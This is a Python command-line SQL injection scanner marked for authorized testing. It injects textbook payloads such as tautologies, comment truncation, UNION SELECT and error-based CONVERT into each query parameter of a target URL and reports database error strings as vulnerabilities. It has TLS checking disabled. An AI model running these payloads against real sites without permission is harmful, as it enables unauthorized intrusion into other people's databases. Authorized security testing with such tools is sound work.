#!/usr/bin/env python3
"""
SQL Injection Scanner
For authorized testing only
"""

import requests
import argparse
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import sys
from colorama import init, Fore, Style

init(autoreset=True)


class SQLInjectionScanner:
    def __init__(self, target_url):
        self.target_url = target_url
        self.vulnerable = False
        self.payloads = [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1'#",
            "admin'--",
            "' UNION SELECT 1,2,3--",
            "' AND 1=CONVERT(int,(SELECT @@version))--",
        ]

    def test_payload(self, url, param, payload):
        """Test a single payload"""
        try:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            params[param] = payload

            new_query = urlencode(params, doseq=True)
            test_url = urlunparse(parsed._replace(query=new_query))

            response = requests.get(test_url, timeout=10, verify=False)

            # Check for SQL error messages
            errors = [
                "SQL syntax",
                "mysql_fetch",
                "ORA-",
                "PostgreSQL",
                "SQLite3::",
                "Warning: mysql",
                "MySqlException",
                "valid MySQL result",
                "MySqlClient.",
            ]

            for error in errors:
                if error.lower() in response.text.lower():
                    return True, error

            return False, None

        except Exception as e:
            return False, str(e)

    def scan(self):
        """Scan URL for SQL injection"""
        print(f"{Fore.CYAN}[*] Scanning: {self.target_url}")

        parsed = urlparse(self.target_url)
        params = parse_qs(parsed.query)

        if not params:
            print(f"{Fore.YELLOW}[!] No parameters found in URL")
            return

        print(f"{Fore.CYAN}[*] Found parameters: {list(params.keys())}")

        for param in params.keys():
            print(f"\n{Fore.CYAN}[*] Testing parameter: {param}")

            for payload in self.payloads:
                is_vuln, error = self.test_payload(self.target_url, param, payload)

                if is_vuln:
                    print(f"{Fore.RED}[✓] VULNERABLE! Parameter: {param}")
                    print(f"{Fore.RED}    Payload: {payload}")
                    print(f"{Fore.RED}    Error: {error}")
                    self.vulnerable = True
                    break
            else:
                print(f"{Fore.GREEN}[✓] Parameter {param} appears safe")

        if self.vulnerable:
            print(f"\n{Fore.RED}[!] SQL Injection vulnerability detected!")
        else:
            print(f"\n{Fore.GREEN}[✓] No SQL Injection vulnerabilities found")


def main():
    parser = argparse.ArgumentParser(description="SQL Injection Scanner")
    parser.add_argument("--url", required=True, help="Target URL")
    args = parser.parse_args()

    scanner = SQLInjectionScanner(args.url)
    scanner.scan()


if __name__ == "__main__":
    main()
